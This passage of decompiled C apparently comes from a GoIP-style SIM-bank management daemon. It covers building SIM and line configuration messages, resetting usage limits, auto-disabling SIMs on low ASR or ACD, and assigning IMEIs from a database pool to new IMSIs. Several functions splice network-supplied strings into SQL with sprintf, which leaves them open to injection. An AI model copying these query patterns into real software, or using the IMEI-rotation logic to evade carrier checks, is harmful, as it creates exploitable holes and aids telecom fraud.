    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = local_85d;
    *(int *)(xchanged->sendbuf + 8) = iVar2;
    xchanged->sendbuf[0xc] = '\x01';
    xchanged->sendlen = 0xd;
  }
  else if (cVar1 == '\x03') {
                    /* Unresolved local var: uint32_t work_t@[???]
                       Unresolved local var: uint32_t sleep_t@[???]
                       Unresolved local var: char sch_type@[???] */
    checkpoint(0,"sendto_from_row","bottom.c",0xc9);
    bVar16 = (DB_ROW)0xffffffef < row;
    bVar17 = row + 4 == (DB_ROW)0x0;
    iVar2 = 6;
    pbVar12 = (byte *)row[4];
    pbVar14 = (byte *)"cycle";
    do {
      if (iVar2 == 0) break;
      iVar2 = iVar2 + -1;
      bVar16 = *pbVar12 < *pbVar14;
      bVar17 = *pbVar12 == *pbVar14;
      pbVar12 = pbVar12 + 1;
      pbVar14 = pbVar14 + 1;
    } while (bVar17);
    bVar16 = (!bVar16 && !bVar17) != bVar16;
    uVar5 = atoi(row[1]);
    iVar2 = atoi(row[2]);
    iVar3 = atoi(row[3]);
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = '\x03';
    *(short *)(xchanged->sendbuf + 8) = (short)uVar5;
    xchanged->sendbuf[10] = bVar16;
    *(int *)(xchanged->sendbuf + 0xc) = iVar2 * 0x3c;
    *(int *)(xchanged->sendbuf + 0x10) = iVar3;
    if (bVar16) {
      bVar17 = (DB_ROW)0xffffffef < row;
      bVar18 = row + 4 == (DB_ROW)0x0;
      iVar2 = 6;
      pbVar12 = (byte *)row[4];
      pbVar14 = (byte *)"daily";
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar17 = *pbVar12 < *pbVar14;
        bVar18 = *pbVar12 == *pbVar14;
        pbVar12 = pbVar12 + 1;
        pbVar14 = pbVar14 + 1;
      } while (bVar18);
      if ((!bVar17 && !bVar18) == bVar17) {
                    /* Unresolved local var: char[2048] daily_buf@[???]
                       Unresolved local var: char * p@[???]
                       Unresolved local var: int i@[???] */
        xchanged->sendlen = 0;
        for (local_10 = 0; local_10 < 7; local_10 = local_10 + 1) {
          iVar2 = xchanged->sendlen;
          xchanged->sendbuf[iVar2 + 0x14] = (char)local_10 + '0';
          xchanged->sendlen = iVar2 + 1;
          iVar2 = xchanged->sendlen;
          xchanged->sendbuf[iVar2 + 0x14] = ')';
          xchanged->sendlen = iVar2 + 1;
          for (local_14 = row[7]; *local_14 != '\0'; local_14 = local_14 + 1) {
            iVar2 = xchanged->sendlen;
            xchanged->sendbuf[iVar2 + 0x14] = *local_14;
            xchanged->sendlen = iVar2 + 1;
            if ((*local_14 == ';') && (local_14[1] != '\0')) {
              iVar2 = xchanged->sendlen;
              xchanged->sendbuf[iVar2 + 0x14] = (char)local_10 + '0';
              xchanged->sendlen = iVar2 + 1;
              iVar2 = xchanged->sendlen;
              xchanged->sendbuf[iVar2 + 0x14] = ')';
              xchanged->sendlen = iVar2 + 1;
            }
          }
        }
      }
      else {
        uVar11 = 0xffffffff;
        pcVar13 = row[5];
        do {
          if (uVar11 == 0) break;
          uVar11 = uVar11 - 1;
          cVar1 = *pcVar13;
          pcVar13 = pcVar13 + 1;
        } while (cVar1 != '\0');
        xchanged->sendlen = ~uVar11 - 1;
        pcVar13 = row[5];
        pcVar15 = xchanged->sendbuf + 0x14;
        for (iVar2 = xchanged->sendlen; iVar2 != 0; iVar2 = iVar2 + -1) {
          *pcVar15 = *pcVar13;
          pcVar13 = pcVar13 + 1;
          pcVar15 = pcVar15 + 1;
        }
      }
    }
    else if (bVar16 == true) {
      uVar11 = 0xffffffff;
      pcVar13 = row[6];
      do {
        if (uVar11 == 0) break;
        uVar11 = uVar11 - 1;
        cVar1 = *pcVar13;
        pcVar13 = pcVar13 + 1;
      } while (cVar1 != '\0');
      xchanged->sendlen = ~uVar11 - 1;
      pcVar13 = row[6];
      pcVar15 = xchanged->sendbuf + 0x14;
      for (iVar2 = xchanged->sendlen; iVar2 != 0; iVar2 = iVar2 + -1) {
        *pcVar15 = *pcVar13;
        pcVar13 = pcVar13 + 1;
        pcVar15 = pcVar15 + 1;
      }
    }
    dlog(0,"sendto_from_row","bottom.c",0xf9,"*****, gid=%d, sch_type=%d, sch:%s",uVar5 & 0xffff,
         bVar16,xchanged->sendbuf + 0x14);
    xchanged->sendlen = xchanged->sendlen + 0x14;
  }
  else if (cVar1 == '\x06') {
                    /* Unresolved local var: uint32_t mid@[???] */
    iVar2 = atoi(row[2]);
    iVar3 = atoi(row[1]);
    dlog(0,"sendto_from_row","bottom.c",0x100,"plan to bind, sid:%d, mid:%d",iVar3,iVar2);
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = '2';
    *(int *)(xchanged->sendbuf + 8) = iVar3;
    *(int *)(xchanged->sendbuf + 0xc) = iVar2;
    xchanged->sendlen = 0x10;
  }
  else if (cVar1 == '\a') {
    iVar2 = atoi(row[1]);
    checkpoint(0,"sendto_from_row","bottom.c",0x109);
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = 'P';
    *(int *)(xchanged->sendbuf + 8) = iVar2;
    if (row[2] == (char *)0x0) {
      xchanged->sendlen = 0xc;
    }
    else {
      uVar5 = 0xffffffff;
      pcVar13 = row[2];
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar13;
        pcVar13 = pcVar13 + 1;
      } while (cVar1 != '\0');
      xchanged->sendlen = ~uVar5 - 1;
      printf("(%d) len=%d %s\n",iVar2,xchanged->sendlen,row[2]);
      pcVar13 = row[2];
      pcVar15 = xchanged->sendbuf + 0xc;
      for (iVar2 = xchanged->sendlen; iVar2 != 0; iVar2 = iVar2 + -1) {
        *pcVar15 = *pcVar13;
        pcVar13 = pcVar13 + 1;
        pcVar15 = pcVar15 + 1;
      }
      xchanged->sendlen = xchanged->sendlen + 0xc;
    }
  }
  sendto_cli(xchanged);
  return;
}



/* FUNCTION sendto_init @ 0804c158 */

void sendto_init(xchanged *xchanged)

{
  DB_RES *pDVar1;
  ssize_t sVar2;
  DB_ROW row;
  
                    /* Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???] */
  if (xchanged->res != (DB_RES *)0x0) {
    db_free_result(xchanged->res);
    checkpoint(0,"sendto_init","bottom.c",0x12f);
  }
  xchanged->init_step = xchanged->init_step + 1;
  switch(xchanged->init_step) {
  default:
    goto switchD_0804c1d3_caseD_0;
  case 1:
    pDVar1 = db_query_store_result
                       (
                       "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name order by sim_name"
                       );
    xchanged->res = pDVar1;
    break;
  case 2:
    pDVar1 = db_query_store_result
                       (
                       "select 4 as type,sim_name,dev_disable,month_remain_time from sim order by sim_name"
                       );
    xchanged->res = pDVar1;
    break;
  case 3:
    pDVar1 = db_query_store_result
                       (
                       "select 2 as type,line_name,goip_team_id,password,zone,0,0 from device_line left join rm_device on device_line.goip_name = rm_device.name order by line_name"
                       );
    xchanged->res = pDVar1;
    break;
  case 4:
    pDVar1 = db_query_store_result
                       ("select 5 as type,line_name,dev_disable from device_line order by line_name"
                       );
    xchanged->res = pDVar1;
    break;
  case 5:
    pDVar1 = db_query_store_result
                       (
                       "select 3 as type,group_id,r_interval,s_interval,type as sch_type,period_chaos,period_fixed,period_daily from scheduler,sim_team where sim_team.scheduler_id=scheduler.id order by sim_team_id"
                       );
    xchanged->res = pDVar1;
    break;
  case 6:
    pDVar1 = db_query_store_result
                       (
                       "select 6 as type,sim_name,plan_line_name from sim where sim_team_id=\'0\' order by sim_name"
                       );
    xchanged->res = pDVar1;
    break;
  case 7:
    pDVar1 = db_query_store_result
                       (
                       "select 7 as type,sim_name,period_limit,count_limit_no_connect from sim order by sim_name"
                       );
    xchanged->res = pDVar1;
    stop_timer(xchanged->logout_timer);
    start_timer(xchanged->logout_timer,0xffffffff);
    break;
  case 8:
    builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
    xchanged->sendbuf[4] = '\x06';
    xchanged->sendlen = 8;
    sVar2 = sendto(xchanged->sock,xchanged->sendbuf,xchanged->sendlen,0x40,
                   (sockaddr *)&xchanged->cli_addr,xchanged->cli_addr_len);
    if (sVar2 < 0) {
      WriteToLog("sendto_init","bottom.c",0x152,"sendto error:%m");
    }
    goto switchD_0804c1d3_caseD_0;
  }
  if (xchanged->res == (DB_RES *)0x0) {
    checkpoint(0,"sendto_init","bottom.c",0x163);
    sendto_init(xchanged);
  }
  else {
    row = db_fetch_row(xchanged->res);
    if (row == (DB_ROW)0x0) {
      checkpoint(0,"sendto_init","bottom.c",0x15c);
      db_free_result(xchanged->res);
      xchanged->res = (DB_RES *)0x0;
      sendto_init(xchanged);
    }
    else {
      sendto_from_row(xchanged,row);
    }
  }
switchD_0804c1d3_caseD_0:
  return;
}



/* FUNCTION reset_call_time_limit @ 0804c3fc */

void reset_call_time_limit(xchanged *xchanged,uint32_t s_id)

{
  char local_80c [2048];
  DB_RES *local_c;
  DB_ROW local_8;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: char[2048] buf@[???]
                       Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???] */
  snprintf(local_80c,0x7ff,"update sim set remain_time=time_limit where sim_name=\'%d\'",s_id);
  db_query(local_80c);
  sprintf(local_80c,"insert into logs set sim_name=\'%d\', log=\'auto reset remain_time\'",s_id);
  db_query(local_80c);
  snprintf(local_80c,0x7ff,
           "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name where sim_name=\'%d\' limit 1"
           ,s_id);
  local_c = db_query_store_result(local_80c);
  if (local_c != (DB_RES *)0x0) {
    local_8 = db_fetch_row(local_c);
    if (local_8 != (DB_ROW)0x0) {
      sendto_from_row(xchanged,local_8);
      builtin_strncpy(xchanged->sendbuf,"4\x12xV",4);
      xchanged->sendbuf[4] = 'S';
      *(uint32_t *)(xchanged->sendbuf + 8) = s_id;
      xchanged->sendlen = 0xc;
      sendto_cli(xchanged);
      db_free_result(local_c);
    }
  }
  return;
}



/* FUNCTION check_sim_disable @ 0804c52f */

void check_sim_disable(xchanged *xchanged,uint32_t s_id)

{
  DB_RES *res;
  DB_ROW row;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
  res = db_query_store_result
                  ("select 4 as type,sim_name,dev_disable,month_remain_time from sim where sim_name=\'%d\'"
                   ,s_id);
  if (res != (DB_RES *)0x0) {
    row = db_fetch_row(res);
    if (row != (DB_ROW)0x0) {
      sendto_from_row(xchanged,row);
      db_free_result(res);
    }
  }
  return;
}



/* FUNCTION reset_call_count_limit @ 0804c584 */

void reset_call_count_limit(xchanged *xchanged,uint32_t s_id)

{
  bool bVar1;
  DB_RES *pDVar2;
  DB_ROW ppcVar3;
  int iVar4;
  int iVar5;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: int change_to_enble@[???] */
  bVar1 = false;
  pDVar2 = db_query_store_result
                     ("select dev_disable,count_limit from sim where sim_name=\'%d\'",s_id);
  if ((pDVar2 != (DB_RES *)0x0) && (ppcVar3 = db_fetch_row(pDVar2), ppcVar3 != (DB_ROW)0x0)) {
                    /* Unresolved local var: int last_dev_disable@[???]
                       Unresolved local var: int count_limit@[???] */
    iVar4 = atoi(*ppcVar3);
    iVar5 = atoi(ppcVar3[1]);
    if ((iVar4 == 1) && ((0 < iVar5 || (iVar5 == -1)))) {
      bVar1 = true;
    }
    db_free_result(pDVar2);
    db_query("update sim set count_remain=count_limit,no_connected_remain=no_connected_limit,dev_disable=if(count_limit>0 or count_limit=-1, 0, dev_disable) where sim_name=\'%d\'"
             ,s_id);
    db_query("insert into logs set sim_name=\'%d\', log=\'auto reset remain count\'",s_id);
    if (bVar1) {
      db_query("insert into logs set sim_name=\'%d\', log=\'auto enable\'",s_id);
      pDVar2 = db_query_store_result
                         ("select 4 as type,sim_name,dev_disable,month_remain_time from sim where sim_name=\'%d\'"
                          ,s_id);
      if ((pDVar2 != (DB_RES *)0x0) && (ppcVar3 = db_fetch_row(pDVar2), ppcVar3 != (DB_ROW)0x0)) {
        sendto_from_row(xchanged,ppcVar3);
        db_free_result(pDVar2);
      }
    }
  }
  return;
}



/* FUNCTION reset_sms_limit @ 0804c6a0 */

void reset_sms_limit(xchanged *xchanged,uint32_t s_id)

{
  char local_80c [2048];
  DB_RES *local_c;
  DB_ROW local_8;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: char[2048] buf@[???] */
  snprintf(local_80c,0x7ff,"update sim set remain_sms=limit_sms where sim_name=\'%d\'",s_id);
  db_query(local_80c);
  sprintf(local_80c,"insert into logs set sim_name=\'%d\', log=\'auto reset remain sms\'",s_id);
  db_query(local_80c);
  snprintf(local_80c,0x7ff,
           "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name where sim_name=\'%d\' limit 1"
           ,s_id);
  local_c = db_query_store_result(local_80c);
  if (local_c != (DB_RES *)0x0) {
    local_8 = db_fetch_row(local_c);
    if (local_8 != (DB_ROW)0x0) {
      sendto_from_row(xchanged,local_8);
      db_free_result(local_c);
    }
  }
  return;
}



/* FUNCTION call_done_auto_disable_check @ 0804c776 */

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void call_done_auto_disable_check(int s_id,int m_id,int duration)

{
  int iVar1;
  char local_440 [1024];
  int local_40;
  int local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  DB_RES *local_28;
  DB_ROW local_24;
  int local_1c;
  int local_18;
  float local_14;
  int local_10;
  int local_c;
  int local_8;
  
                    /* Unresolved local var: int asr_enable@[???]
                       Unresolved local var: int asr_c@[???]
                       Unresolved local var: int asr_limit@[???]
                       Unresolved local var: int acd_enable@[???]
                       Unresolved local var: int acd_c@[???]
                       Unresolved local var: int acd_limit@[???]
                       Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: DB_ROW row2@[???]
                       Unresolved local var: char[1024] sql@[???] */
  memcpy(local_440,
         "select auto_disable_low_asr,auto_disable_asr_number,auto_disable_asr_threshold,auto_disable_low_acd,auto_disable_acd_number,auto_disable_acd_threshold from system"
         ,0xa3);
  local_28 = db_query_store_result(local_440);
  local_24 = db_fetch_row(local_28);
  if (local_24 != (DB_ROW)0x0) {
    local_40 = atoi(*local_24);
    local_3c = atoi(local_24[1]);
    local_38 = atoi(local_24[2]);
    local_34 = atoi(local_24[3]);
    local_30 = atoi(local_24[4]);
    local_2c = atoi(local_24[5]);
  }
  if (local_28 != (DB_RES *)0x0) {
    db_free_result(local_28);
  }
  local_28 = (DB_RES *)0x0;
  if ((((duration == 0) && (local_40 != 0)) && (0 < local_3c)) && (0 < local_38)) {
                    /* Unresolved local var: int call_c@[???]
                       Unresolved local var: int call_c_a@[???]
                       Unresolved local var: float asr_rate@[???] */
    local_1c = 0;
    local_18 = 0;
    sprintf(local_440,
            "select duration from call_record where dir=0 and duration>=0 and sim_name=\'%d\' and imsi=(select imsi from call_record where dir=0 and duration>=0 and sim_name=\'%d\'order by id desc limit 1) order by id desc limit %d"
            ,s_id,s_id,local_3c);
    local_28 = db_query_store_result(local_440);
    while (local_24 = db_fetch_row(local_28), local_24 != (DB_ROW)0x0) {
      iVar1 = atoi(*local_24);
      if (0 < iVar1) {
        local_1c = local_1c + 1;
      }
      local_18 = local_18 + 1;
    }
    if (local_28 != (DB_RES *)0x0) {
      db_free_result(local_28);
    }
    local_14 = (float)local_1c / (float)local_18;
    dlog(0,"call_done_auto_disable_check","bottom.c",0x1e5,"asr:%f, asr_limit:%d count:%d, asr_c:%d"
         ,(double)local_14,local_38,local_18,local_3c);
    if ((local_18 == local_3c) && (_DAT_0805c4a4 * local_14 < (float)local_38)) {
      sprintf(local_440,"update sim set dev_disable=1 where sim_name=\'%d\'",s_id);
      db_query(local_440);
      sprintf(local_440,
              "insert into logs set team_id=\'0\', sim_name=\'%d\', line_name=\'%d\',log=\'ASR of last %d calls is %.1f%% lower than %d%%, auto enable\', type=9"
              ,s_id,m_id,local_3c,(double)local_14,local_38);
      db_query(local_440);
    }
  }
  if (((0 < duration) && (local_34 != 0)) && ((0 < local_30 && (0 < local_2c)))) {
                    /* Unresolved local var: int call_c_a@[???]
                       Unresolved local var: int duration_a@[???]
                       Unresolved local var: int acd_hva@[???] */
    local_10 = 0;
    local_c = 0;
    sprintf(local_440,
            "select duration from call_record where dir=0 and duration>0 and sim_name=\'%d\' and imsi=(select imsi from call_record where dir=0 and duration>=0 and sim_name=\'%d\' order by id desc limit 1) order by id desc limit %d"
            ,s_id,s_id,local_30);
    local_28 = db_query_store_result(local_440);
    while (local_24 = db_fetch_row(local_28), local_24 != (DB_ROW)0x0) {
      iVar1 = atoi(*local_24);
      local_c = local_c + iVar1;
      local_10 = local_10 + 1;
    }
    if (local_28 != (DB_RES *)0x0) {
      db_free_result(local_28);
    }
    local_8 = local_c / local_10;
    dlog(0,"call_done_auto_disable_check","bottom.c",0x1f8,
         "acd:%ds, acd_limit:%ds count:%d, acd_c:%d",local_8,local_2c,local_10,local_30);
    if ((local_10 == local_30) && (local_8 < local_2c)) {
      sprintf(local_440,"update sim set dev_disable=1 where sim_name=\'%d\'",s_id);
      db_query(local_440);
      sprintf(local_440,
              "insert into logs set team_id=\'0\', sim_name=\'%d\', line_name=\'%d\',log=\'ASD of last %d calls is %dS less than %dS, auto enable\', type=9"
              ,s_id,m_id,local_30,local_8,local_2c);
      db_query(local_440);
    }
  }
  return;
}



/* FUNCTION set_imei @ 0804cb6e */

void set_imei(int s_id,char *imei,int line_name)

{
  char local_40c [1024];
  DB_RES *local_c;
  DB_ROW local_8;
  
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: char[1024] buf@[???] */
  sprintf(local_40c,"update sim set imei=\'%s\' where sim_name=\'%d\'",imei,s_id);
  db_query(local_40c);
  memset(xchanged->sendbuf,0,0x800);
  sprintf(local_40c,
          "select 1 as type,sim_name,sim_team_id,password,0,imei,remain_time,time_unit,imei_mode,no_ring_limit,no_answer_limit,short_call_limit,short_time,imsi,last_imei,remain_sms from sim left join sim_bank on sim.bank_name=sim_bank.name where sim_name=\'%d\'"
          ,s_id);
  local_c = db_query_store_result(local_40c);
  if (local_c != (DB_RES *)0x0) {
    local_8 = db_fetch_row(local_c);
    if (local_8 != (DB_ROW)0x0) {
      sendto_from_row(xchanged,local_8);
      db_free_result(local_c);
    }
  }
  return;
}



/* FUNCTION check_imei_imsi @ 0804cc35 */

void check_imei_imsi(int sid,char *imsi)

{
  char local_424 [1040];
  DB_RES *local_14;
  DB_ROW local_10;
  int local_c;
  int local_8;
  
  local_424[0] = '\0';
  local_424[1] = '\0';
  local_424[2] = '\0';
  local_424[3] = '\0';
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: char[1024] sql@[???]
                       Unresolved local var: char[16] imei@[???]
                       Unresolved local var: int sqlid@[???]
                       Unresolved local var: int line_name@[???] */
  local_424[4] = '\0';
  local_424[5] = '\0';
  local_424[6] = '\0';
  local_424[7] = '\0';
  local_424[8] = '\0';
  local_424[9] = '\0';
  local_424[10] = '\0';
  local_424[0xb] = '\0';
  local_424[0xc] = '\0';
  local_424[0xd] = '\0';
  local_424[0xe] = '\0';
  local_424[0xf] = '\0';
  local_c = 0;
  sprintf(local_424 + 0x10,"select line_name from sim where sim_name=\'%d\' and imei_mode=4",sid);
  local_14 = db_query_store_result(local_424 + 0x10);
  local_10 = db_fetch_row(local_14);
  if (local_10 == (DB_ROW)0x0) {
    db_free_result(local_14);
  }
  else {
    local_8 = atoi(*local_10);
    db_free_result(local_14);
    sprintf(local_424 + 0x10,
            "select id, imei from imei_db where imsi=\'%s\' order by id desc limit 1",imsi);
    local_14 = db_query_store_result(local_424 + 0x10);
    local_10 = db_fetch_row(local_14);
    if (local_10 == (DB_ROW)0x0) {
      builtin_strncpy(local_424 + 0x10,
                      "select id, imei from imei_db where imsi=\'\' order by used asc",0x3d);
      local_14 = db_query_store_result(local_424 + 0x10);
      local_10 = db_fetch_row(local_14);
      if (local_10 == (DB_ROW)0x0) {
        sprintf(local_424 + 0x10,"insert into logs set sim_name=\'%d\',log=\'%s\'",sid,
                "No find imei from database");
        db_query(local_424 + 0x10);
      }
      else {
        local_c = atoi(*local_10);
        strncpy(local_424,local_10[1],0xf);
        db_free_result(local_14);
        sprintf(local_424 + 0x10,
                "update imei_db set imsi=\'%s\',sim_name=\'%d\', used_time=now(),used=used+1 where id=\'%d\'"
                ,imsi,sid,local_c);
        db_query(local_424 + 0x10);
        sprintf(local_424 + 0x10,
                "insert into logs set sim_name=\'%d\',line_name=\'%d\',log=\'new IMSI:%s, IMEI:%s\'"
                ,sid,local_8,imsi,local_424);
        db_query(local_424 + 0x10);
        set_imei(sid,local_424,local_8);
      }
    }
    else {
      local_c = atoi(*local_10);
      strncpy(local_424,local_10[1],0xf);
      db_free_result(local_14);
      sprintf(local_424 + 0x10,
              "update imei_db set imsi=\'%s\',sim_name=\'%d\', used_time=now() where id=\'%d\'",imsi
              ,sid,local_c);
      db_query(local_424 + 0x10);
      sprintf(local_424 + 0x10,
              "insert into logs set sim_name=\'%d\',line_name=\'%d\',log=\'old IMSI:%s, IMEI:%s\'",
              sid,local_8,imsi,local_424);
      db_query(local_424 + 0x10);
      set_imei(sid,local_424,local_8);
    }
  }
  return;
}



/* FUNCTION check_imei_imsi2 @ 0804cfa1 */

void check_imei_imsi2(int sid,char *imsi)

{
  char local_420 [1040];
  DB_RES *local_10;
  DB_ROW local_c;
  int local_8;
  
  local_420[0] = '\0';
  local_420[1] = '\0';
  local_420[2] = '\0';
  local_420[3] = '\0';
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???]
                       Unresolved local var: char[1024] sql@[???]
                       Unresolved local var: char[16] imei@[???]
                       Unresolved local var: int sqlid@[???] */
  local_420[4] = '\0';
  local_420[5] = '\0';
  local_420[6] = '\0';
  local_420[7] = '\0';
  local_420[8] = '\0';
  local_420[9] = '\0';
  local_420[10] = '\0';
  local_420[0xb] = '\0';
  local_420[0xc] = '\0';
  local_420[0xd] = '\0';
  local_420[0xe] = '\0';
  local_420[0xf] = '\0';
  local_8 = 0;
  sprintf(local_420 + 0x10,"select id from sim where sim_name=\'%d\' and imei_mode=4",sid);
  local_10 = db_query_store_result(local_420 + 0x10);
  local_c = db_fetch_row(local_10);
  if (local_c == (DB_ROW)0x0) {
    db_free_result(local_10);
  }
  else {
    if (local_10 != (DB_RES *)0x0) {
      db_free_result(local_10);
    }
    sprintf(local_420 + 0x10,
            "select id, imei from imei_db where imsi=\'%s\' order by id desc limit 1",imsi);
    local_10 = db_query_store_result(local_420 + 0x10);
    local_c = db_fetch_row(local_10);
    if (local_c == (DB_ROW)0x0) {
      builtin_strncpy(local_420 + 0x10,
                      "select id, imei from imei_db where imsi=\'\' order by used asc",0x3d);
      local_10 = db_query_store_result(local_420 + 0x10);
      local_c = db_fetch_row(local_10);
      if (local_c == (DB_ROW)0x0) {
        sprintf(local_420 + 0x10,"insert into logs set sim_name=\'%d\',log=\'%s\'",sid,
                "No find imei from database");
        db_query(local_420 + 0x10);
      }
      else {
        local_8 = atoi(*local_c);
        strncpy(local_420,local_c[1],0xf);
        db_free_result(local_10);
        sprintf(local_420 + 0x10,
                "update imei_db set imsi=\'%s\',sim_name=\'%d\', used_time=now(),used=used+1 where id=\'%d\'"
                ,imsi,sid,local_8);
        db_query(local_420 + 0x10);
        sprintf(local_420 + 0x10,"insert into logs set sim_name=\'%d\',log=\'new IMSI:%s, IMEI:%s\'"
                ,sid,imsi,local_420);
        db_query(local_420 + 0x10);
        set_imei(sid,local_420,0);
      }
    }
    else {
      local_8 = atoi(*local_c);
      strncpy(local_420,local_c[1],0xf);
      db_free_result(local_10);
      sprintf(local_420 + 0x10,
              "update imei_db set imsi=\'%s\',sim_name=\'%d\', used_time=now() where id=\'%d\'",imsi
              ,sid,local_8);
      db_query(local_420 + 0x10);
      set_imei(sid,local_420,0);
    }
  }
  return;
}



/* FUNCTION handle_bottom_msg @ 0804d2bb */

void handle_bottom_msg(xchanged *xchanged,uchar *buf,int len)

{
  ssize_t sVar1;
  time_t tVar2;
  int iVar3;
  char *pcVar4;
  byte *pbVar5;
  char *pcVar6;
  byte *pbVar7;
  undefined1 uVar8;
  bool bVar9;
  undefined1 uVar10;
  bool bVar11;
  bool bVar12;
  uchar *puVar13;
  undefined4 local_1378;
  char local_1369 [4096];
  byte local_369 [4];
  char cStack_365;
  char local_364;
  char local_363 [2];
  char cStack_361;
  char cStack_360;
  char local_35f [3];
  char local_35c;
  char acStack_35b [498];
  char local_169 [32];
  char local_149;
  undefined4 local_148;
  int local_144;
  undefined1 local_13d;
  undefined4 local_13c;
  int local_138;
  uint32_t local_134;
  int local_130;
  int local_12c;
  byte local_125;
  int local_124;
  byte *local_120;
  int local_11c;
  DB_RES *local_118;
  DB_ROW local_114;
  int local_110;
  uchar local_109;
  int local_108;
  uchar local_101;
  DB_RES *local_100;
  DB_ROW local_fc;
  int local_f8;
  int local_f4;
  int local_f0;
  int local_ec;
  undefined4 local_e8;
  undefined4 local_e4;
  undefined4 local_e0;
  DB_RES *local_dc;
  DB_ROW local_d8;
  int local_d4;
  int local_cc;
  int local_c8;
  int local_c4;
  DB_RES *local_c0;
  DB_ROW local_bc;
  DB_RES *local_b8;
  DB_ROW local_b4;
  int local_b0;
  ushort local_aa;
  DB_RES *local_a8;
  DB_ROW local_a4;
  int local_a0;
  int local_9c;
  int local_98;
  int local_94;
  int local_90;
  int local_8c;
  undefined4 local_88;
  DB_RES *local_84;
  DB_ROW local_80;
  DB_ROW local_7c;
  char *local_78;
  char *local_74;
  char *local_70;
  char *local_6c;
  int local_68;
  int local_64;
  undefined4 local_60;
  undefined4 local_5c;
  int local_58;
  int local_54;
  int local_50;
  int local_4c;
  int local_48;
  DB_RES *local_44;
  DB_ROW local_40;
  int local_3c;
  int local_38;
  int local_34;
  uchar local_2d;
  DB_RES *local_2c;
  DB_ROW local_28;
  DB_ROW local_24;
  undefined4 local_20;
  undefined4 local_1c;
  uchar local_16;
  uchar local_15;
  uchar local_14;
  uchar local_13;
  uchar local_12;
  uchar local_11;
  
                    /* Unresolved local var: uint32_t checksum@[???]
                       Unresolved local var: uchar action@[???]
                       Unresolved local var: uchar * p@[???] */
  local_120 = buf;
  local_124 = *(int *)buf;
  checkpoint(0,"handle_bottom_msg","bottom.c",0x27e);
  if (local_124 != 0x56781234) {
    return;
  }
  local_125 = buf[4];
  dlog(0,"handle_bottom_msg","bottom.c",0x283,"action:%d %d",local_125,0x46);
  if (local_125 == 5) {
    checkpoint(0,"handle_bottom_msg","bottom.c",0x285);
    stop_timer(xchanged->ka_timer);
    start_timer(xchanged->ka_timer,1);
    xchanged->init_step = 0;
    xchanged->bottom_alive = 1;
    machine_data_init();
    db_query2("update system set bottom_alive=1");
    goto LAB_08050a1d;
  }
  if (local_125 == 4) {
    checkpoint(0,"handle_bottom_msg","bottom.c",0x28e);
    stop_timer(xchanged->ka_timer);
    start_timer(xchanged->ka_timer,1);
    if (xchanged->bottom_alive == 0) {
      xchanged->bottom_alive = 1;
      db_query2("update system set bottom_alive=1");
    }
    goto LAB_08050a1d;
  }
  if (local_125 == 10) {
                    /* Unresolved local var: uint32_t sid@[???]
                       Unresolved local var: uint32_t lid@[???]
                       Unresolved local var: char[512] sql@[???] */
    checkpoint(0,"handle_bottom_msg","bottom.c",0x299);
    local_11c = *(int *)(buf + 8);
    local_12c = *(int *)(buf + 0xc);
    sprintf((char *)local_369,"update sim set line_name=\'0\' where line_name=\'%d\'",local_12c);
    db_query((char *)local_369);
    sprintf((char *)local_369,"update sim set line_name=\'%d\' where sim_name=\'%d\'",local_12c,
            local_11c);
    db_query((char *)local_369);
    if (local_11c != 0) {
                    /* Unresolved local var: DB_RES * res@[???]
                       Unresolved local var: DB_ROW row@[???] */
      sprintf((char *)local_369,"select count_limit_no_connect from sim where sim_name=\'%d\'",
              local_11c);
      local_118 = db_query_store_result((char *)local_369);
      if ((local_118 != (DB_RES *)0x0) &&
         (local_114 = db_fetch_row(local_118), local_114 != (DB_ROW)0x0)) {
                    /* Unresolved local var: int call_count_no_connect@[???] */
        local_130 = atoi(*local_114);
        local_125 = 0x52;
        dlog(0,"handle_bottom_msg","bottom.c",0x2b1,
             "set call_count_no_connect, sid:%d, call_count_no_connect:%d",local_11c,local_130);
        *(int *)xchanged->sendbuf = local_124;
        xchanged->sendbuf[4] = local_125;
        *(int *)(xchanged->sendbuf + 8) = local_12c;
        *(int *)(xchanged->sendbuf + 0xc) = local_130;
        xchanged->sendlen = 0x10;
        sendto_cli(xchanged);
      }
      if (local_118 != (DB_RES *)0x0) {
        db_free_result(local_118);
      }
      local_118 = (DB_RES *)0x0;
      local_369[0] = 0;
    }
